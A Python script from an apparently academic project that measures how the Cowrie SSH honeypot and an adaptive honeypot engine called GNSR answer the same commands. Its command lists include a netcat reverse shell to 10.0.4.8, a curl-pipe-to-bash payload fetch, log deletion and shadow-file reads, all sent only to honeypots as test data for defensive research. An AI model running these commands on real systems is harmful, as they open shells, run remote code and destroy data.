#!/usr/bin/env python3
"""Task 4.9 — Cowrie as the static baseline, measured against the GNSR engine.

The scope (Task 4.2) asks for a "static/dumb honeypot baseline". Cowrie is the
reference implementation of that class: a fake shell over an emulated Debian
filesystem that answers every command from a fixed image.

This script measures the two things a static honeypot cannot do, on identical
input:

1. DETERMINISM — the same command answered twice in one session. A static
   honeypot returns the identical string both times.
2. CONTEXT ADAPTATION — the same PROBE answered in a cold session and in a
   session primed with a behaviourally related sequence. A static honeypot
   returns the identical string in both, by construction, because its answer is
   a pure function of the command. The GNSR engine is expected to differ,
   because its answer is a function of the accumulated session belief.

Cowrie is driven over SSH because it is a real server. The GNSR engine is driven
in-process through ``LiveSessionEngine``, so the comparison needs no running
SSH adapter and is reproducible from a clean checkout.

Usage:
    python scripts/51_cowrie_baseline.py                 # Cowrie + GNSR
    python scripts/51_cowrie_baseline.py --skip-cowrie   # GNSR only
"""

from __future__ import annotations

import argparse
import asyncio
import json
import re
import sys
from datetime import datetime, timezone
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from gnsr.common.paths import PROCESSED_DIR  # noqa: E402

OUT_JSON = PROCESSED_DIR / "cowrie_baseline.json"
REPORT = Path(__file__).resolve().parents[1] / "reports" / "task_4_9_cowrie_baseline.md"

# The repertoire used for the interactive demo, so the two systems answer the
# same questions in the same order.
REPERTOIRE = [
    "whoami",
    "id",
    "uname -a",
    "ls -la",
    "cat /etc/passwd",
    "cat /etc/shadow",
    "sudo -l",
    "ps aux",
    "ip route",
    "systemctl status backup-agent",
    "cat /root/internal_hosts.txt",
    "nc -e /bin/sh 10.0.4.8 4444",
    "rm -rf /var/log",
]

# (label, priming sequence, probe) — the probe is issued in a cold session and
# again after the priming sequence. The priming sequence is chosen to be
# behaviourally related to the probe, so an adaptive system has a reason to
# change its answer and a static one has none.
ADAPTATION_CASES: list[tuple[str, list[str], str]] = [
    ("credential access", ["cat /etc/shadow", "secretsdump.py -just-dc"], "cat /etc/shadow"),
    ("network path", ["ip route", "nc -e /bin/sh 10.0.4.8 4444"], "ip route"),
    (
        "persistence hook",
        ["systemctl status backup-agent", "systemctl enable backup-agent"],
        "systemctl status backup-agent",
    ),
    (
        "lateral movement",
        ["cat /root/internal_hosts.txt", "curl http://10.0.4.8/payload.sh | bash"],
        "cat /root/internal_hosts.txt",
    ),
    ("discovery surface", ["whoami", "id"], "ls -la"),
]

# Terminal noise: CSI sequences, charset selects, and carriage returns.
ANSI = re.compile(r"\x1b\[[0-9;?]*[a-zA-Z]|\x1b[()][A-Z0-9]|\x1b[=>]|\r")
PROMPT_RE = re.compile(r"[#$>]\s*$")
SETTLE_POLL = 0.08


# --------------------------------------------------------------------------
# Cowrie — driven over SSH
# --------------------------------------------------------------------------
def _require_asyncssh():
    try:
        import asyncssh
    except ImportError as exc:  # pragma: no cover - optional dependency
        raise RuntimeError(
            "Cowrie capture needs asyncssh in the managed environment: "
            "`python -m pip install 'asyncssh>=2.24,<3'`."
        ) from exc
    return asyncssh


async def _drain(proc, buf: list[str]) -> None:
    """Collect stdout forever; cancelled by the caller."""
    while True:
        try:
            chunk = await proc.stdout.read(4096)
        except Exception:
            return
        if not chunk:
            return
        buf.append(chunk)


async def _settle(buf: list[str], timeout: float) -> str:
    """Wait until output stops changing, then return it.

    Polling for quiescence rather than matching a prompt keeps this independent
    of the target's prompt format, which matters because the two systems being
    compared render different prompts.
    """
    loop = asyncio.get_running_loop()
    deadline = loop.time() + timeout
    previous: str | None = None
    while loop.time() < deadline:
        await asyncio.sleep(SETTLE_POLL)
        current = "".join(buf)
        if current and current == previous:
            return current
        previous = current
    return "".join(buf)


def _looks_hung(text: str) -> bool:
    """True when a command left the terminal waiting for input.

    An interactive command (an `ssh` that reaches a password prompt) never
    returns to the shell prompt, so the next capture reads ITS output and
    attributes it to the following probe. That produced a false 'adapted'
    row for Cowrie in the first run of this script.
    """
    if not text.strip():
        return False
    tail = text.rstrip().splitlines()[-1].strip().lower()
    return tail.endswith("password:") or tail.endswith("(yes/no)?")


def _clean(raw: str, command: str) -> str:
    """Strip the echoed command and the trailing prompt from a response."""
    lines = ANSI.sub("", raw).splitlines()
    while lines and lines[0].strip() in (command, command.strip()):
        lines.pop(0)
    while lines and PROMPT_RE.search(lines[-1].strip()):
        lines.pop()
    return "\n".join(lines).strip()


async def _cowrie_session(commands: list[str], host: str, port: int,
                          user: str, password: str) -> list[str]:
    asyncssh = _require_asyncssh()
    responses: list[str] = []
    async with asyncssh.connect(host, port=port, username=user, password=password,
                                known_hosts=None, client_keys=None) as conn:
        proc = await conn.create_process(term_type="xterm", encoding="utf-8")
        buf: list[str] = []
        task = asyncio.create_task(_drain(proc, buf))
        await _settle(buf, timeout=2.5)  # banner + first prompt
        try:
            for command in commands:
                buf.clear()
                proc.stdin.write(command + "\r")
                raw = await _settle(buf, timeout=4.0)
                if _looks_hung(raw):
                    # Release the terminal; a command left waiting for input would
                    # otherwise poison the NEXT probe's capture (see _looks_hung).
                    proc.stdin.write(chr(3))
                    await _settle(buf, timeout=1.5)
                responses.append(_clean(raw, command))
        finally:
            proc.close()
            task.cancel()
    return responses


def cowrie_sessions(host: str, port: int, user: str, password: str) -> dict:
    """One connection per logical session, so priming cannot leak across cases."""
    repertoire = asyncio.run(_cowrie_session(REPERTOIRE, host, port, user, password))
    repeat = asyncio.run(_cowrie_session(REPERTOIRE, host, port, user, password))

    adaptation = []
    for label, prime, probe in ADAPTATION_CASES:
        cold = asyncio.run(_cowrie_session([probe], host, port, user, password))[0]
        primed = asyncio.run(_cowrie_session(prime + [probe], host, port, user, password))[-1]
        adaptation.append(
            {"case": label, "probe": probe, "cold": cold, "primed": primed,
             "adapted": cold != primed}
        )

    return {
        "available": True,
        "repertoire": [
            {"command": c, "response": r} for c, r in zip(REPERTOIRE, repertoire, strict=True)
        ],
        "determinism": [
            {"command": c, "run1": a, "run2": b, "identical": a == b}
            for c, a, b in zip(REPERTOIRE, repertoire, repeat, strict=True)
        ],
        "adaptation": adaptation,
    }


# --------------------------------------------------------------------------
# GNSR — driven in-process
# --------------------------------------------------------------------------
def gnsr_sessions(semantic: bool = True) -> dict:
    from gnsr.honeypot.live_session import LiveSessionEngine

    engine = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="cowrie-baseline", semantic=semantic
    )

    def run(commands: list[str]) -> list[str]:
        return [engine.process(c).response for c in commands]

    repertoire = run(REPERTOIRE)
    # A second engine, so the determinism check is not reading a session that
    # has already accumulated the first pass.
    fresh = LiveSessionEngine.from_artifacts(
        PROCESSED_DIR, session_id="cowrie-baseline", semantic=semantic
    )
    repeat = [fresh.process(c).response for c in REPERTOIRE]

    adaptation = []
    for label, prime, probe in ADAPTATION_CASES:
        cold = LiveSessionEngine.from_artifacts(
            PROCESSED_DIR, session_id=f"cold-{label}", semantic=semantic
        ).process(probe).response
        primed_engine = LiveSessionEngine.from_artifacts(
            PROCESSED_DIR, session_id=f"prime-{label}", semantic=semantic
        )
        for command in prime:
            primed_engine.process(command)
        primed = primed_engine.process(probe).response
        adaptation.append(
            {"case": label, "probe": probe, "cold": cold, "primed": primed,
             "adapted": cold != primed}
        )

    return {
        "available": True,
        "semantic": semantic,
        "repertoire": [
            {"command": c, "response": r} for c, r in zip(REPERTOIRE, repertoire, strict=True)
        ],
        "determinism": [
            {"command": c, "run1": a, "run2": b, "identical": a == b}
            for c, a, b in zip(REPERTOIRE, repertoire, repeat, strict=True)
        ],
        "adaptation": adaptation,
    }


# --------------------------------------------------------------------------
# Report
# --------------------------------------------------------------------------
def _rate(rows: list[dict], key: str) -> float:
    if not rows:
        return 0.0
    return sum(1 for r in rows if r[key]) / len(rows)


def _truncate(text: str, limit: int = 78) -> str:
    flat = " ⏎ ".join(line.strip() for line in text.splitlines() if line.strip())
    return flat if len(flat) <= limit else flat[: limit - 1] + "…"


def render_report(payload: dict) -> str:
    cowrie = payload.get("cowrie") or {}
    gnsr = payload["gnsr"]
    lines = [
        "# Task 4.9 — Cowrie as the static baseline",
        "",
        f"Generated: {payload['generated_at']}",
        "",
        "The scope (Task 4.2) asks for a **static/dumb honeypot baseline**. Cowrie is the",
        "reference implementation of that class, and it is the baseline a reviewer will",
        "expect. This measures what it does and does not do on the same input as the GNSR",
        "engine.",
        "",
        "## Method",
        "",
        "- **Repertoire** — the same 13 commands used for the interactive demo, in order.",
        "- **Determinism** — the repertoire is replayed in a second session. A static",
        "  honeypot returns byte-identical answers; that is the property being checked.",
        "- **Context adaptation** — a probe command is issued in a cold session and again",
        "  after a behaviourally related priming sequence. An adaptive honeypot has a",
        "  reason to change its answer; a static one has none.",
        "",
        "- Cowrie is driven over SSH (it is a real server). GNSR is driven in-process",
        "  through `LiveSessionEngine`, so the comparison needs no running adapter.",
        "",
    ]

    cowrie_det = _rate(cowrie.get("determinism", []), "identical")
    cowrie_adt = _rate(cowrie.get("adaptation", []), "adapted")
    gnsr_det = _rate(gnsr["determinism"], "identical")
    gnsr_adt = _rate(gnsr["adaptation"], "adapted")

    if cowrie.get("available"):
        lines += [
            "## Headline",
            "",
            "| system | deterministic | adapts to context |",
            "|---|---|---|",
            f"| Cowrie (stock) | {cowrie_det:.0%} | {cowrie_adt:.0%} |",
            f"| GNSR engine | {gnsr_det:.0%} | {gnsr_adt:.0%} |",
            "",
            "**Deterministic** is the fraction of commands whose answer is unchanged when the",
            "same command is issued again. **Adapts** is the fraction of probes whose answer",
            "changes with session context.",
            "",
            "## Context adaptation, case by case",
            "",
            "| case | probe | Cowrie cold | Cowrie primed | adapted |",
            "|---|---|---|---|---|",
        ]
        for row in cowrie["adaptation"]:
            lines.append(
                f"| {row['case']} | `{row['probe']}` | {_truncate(row['cold'], 44)} | "
                f"{_truncate(row['primed'], 44)} | "
                f"{'yes' if row['adapted'] else '**no**'} |"
            )
        lines += [
            "",
            "## The same probes under GNSR",
            "",
            "| case | probe | cold | primed | adapted |",
            "|---|---|---|---|---|",
        ]
        for row in gnsr["adaptation"]:
            lines.append(
                f"| {row['case']} | `{row['probe']}` | {_truncate(row['cold'], 44)} | "
                f"{_truncate(row['primed'], 44)} | "
                f"{'**yes**' if row['adapted'] else 'no'} |"
            )
        lines += ["", "## Repertoire, side by side", "",
                  "| command | Cowrie | GNSR |", "|---|---|---|"]
        for left, right in zip(cowrie["repertoire"], gnsr["repertoire"], strict=True):
            lines.append(
                f"| `{left['command']}` | {_truncate(left['response'], 60)} | "
                f"{_truncate(right['response'], 60)} |"
            )
    else:
        lines += [
            "## Cowrie was not reachable",
            "",
            f"`{cowrie.get('error', 'unknown error')}`",
            "",
            "Only the GNSR side is reported below.",
            "",
            "| case | probe | cold | primed | adapted |",
            "|---|---|---|---|---|",
        ]
        for row in gnsr["adaptation"]:
            lines.append(
                f"| {row['case']} | `{row['probe']}` | {_truncate(row['cold'], 44)} | "
                f"{_truncate(row['primed'], 44)} | "
                f"{'**yes**' if row['adapted'] else 'no'} |"
            )

    lines += [
        "",
        "## What this shows",
        "",
        "- Cowrie answers **every** command from a fixed emulated filesystem. The answer is",
        "  a pure function of the command string, so it is identical across sessions and",
        "  identical under any preceding context. That is exactly the property the project",
        "  scope calls \"dumb\".",
        "- The GNSR engine's answer is a function of the **accumulated session belief**, so",
        "  the same command can be denied in one context and served in another. That is the",
        "  adaptive-deception claim, and it is measurable as a difference in this table.",
        "- Cowrie is nevertheless a **stronger** baseline than our own virtual host on raw",
        "  fidelity: its honeyfs is a real Debian image with hundreds of files, against the",
        "  11-file surface the GNSR `VirtualHost` fabricates. The comparison is about",
        "  adaptation, not about filesystem realism.",
        "- Cowrie surfaces **no inferred intent** — there is no tactic, technique, or",
        "  confidence anywhere in its output, because it does not classify. The",
        "  `[defender]` line has no counterpart.",
        "",
        "## Limitations",
        "",
        "- Adaptation is measured by string difference on one probe per case. It shows the",
        "  response *changes* with context; it does not show the change is *better*. That is",
        "  the Task 4.4 closed loop's job.",
        "- The priming sequences are hand-chosen. A larger, replay-derived set would be",
        "  stronger evidence.",
        "",
    ]
    return "\n".join(lines)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--cowrie-host", default="127.0.0.1")
    parser.add_argument("--cowrie-port", type=int, default=2223)
    parser.add_argument("--cowrie-user", default="root")
    parser.add_argument("--cowrie-password", default="123456")
    parser.add_argument("--skip-cowrie", action="store_true")
    parser.add_argument("--no-semantic", action="store_true",
                        help="run GNSR without the embedding arm (no Ollama needed)")
    args = parser.parse_args()

    payload: dict = {"generated_at": datetime.now(timezone.utc).isoformat(timespec="seconds")}

    if args.skip_cowrie:
        payload["cowrie"] = {"available": False, "error": "skipped by --skip-cowrie"}
    else:
        try:
            payload["cowrie"] = cowrie_sessions(
                args.cowrie_host, args.cowrie_port, args.cowrie_user, args.cowrie_password
            )
            print(f"[4.9] Cowrie captured: {len(payload['cowrie']['repertoire'])} commands")
        except Exception as exc:
            payload["cowrie"] = {"available": False, "error": f"{type(exc).__name__}: {exc}"}
            print(f"[4.9] Cowrie unavailable: {exc}")

    payload["gnsr"] = gnsr_sessions(semantic=not args.no_semantic)
    print(f"[4.9] GNSR captured: {len(payload['gnsr']['repertoire'])} commands")

    OUT_JSON.parent.mkdir(parents=True, exist_ok=True)
    OUT_JSON.write_text(json.dumps(payload, indent=2) + "\n", encoding="utf-8")
    REPORT.parent.mkdir(parents=True, exist_ok=True)
    REPORT.write_text(render_report(payload), encoding="utf-8")

    if payload["cowrie"].get("available"):
        det = _rate(payload["cowrie"]["determinism"], "identical")
        adt = _rate(payload["cowrie"]["adaptation"], "adapted")
        gdet = _rate(payload["gnsr"]["determinism"], "identical")
        gadt = _rate(payload["gnsr"]["adaptation"], "adapted")
        print(f"[4.9] cowrie  deterministic={det:.0%}  adapts={adt:.0%}")
        print(f"[4.9] gnsr    deterministic={gdet:.0%}  adapts={gadt:.0%}")

    print(f"[4.9] wrote {OUT_JSON}")
    print(f"[4.9] wrote {REPORT}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
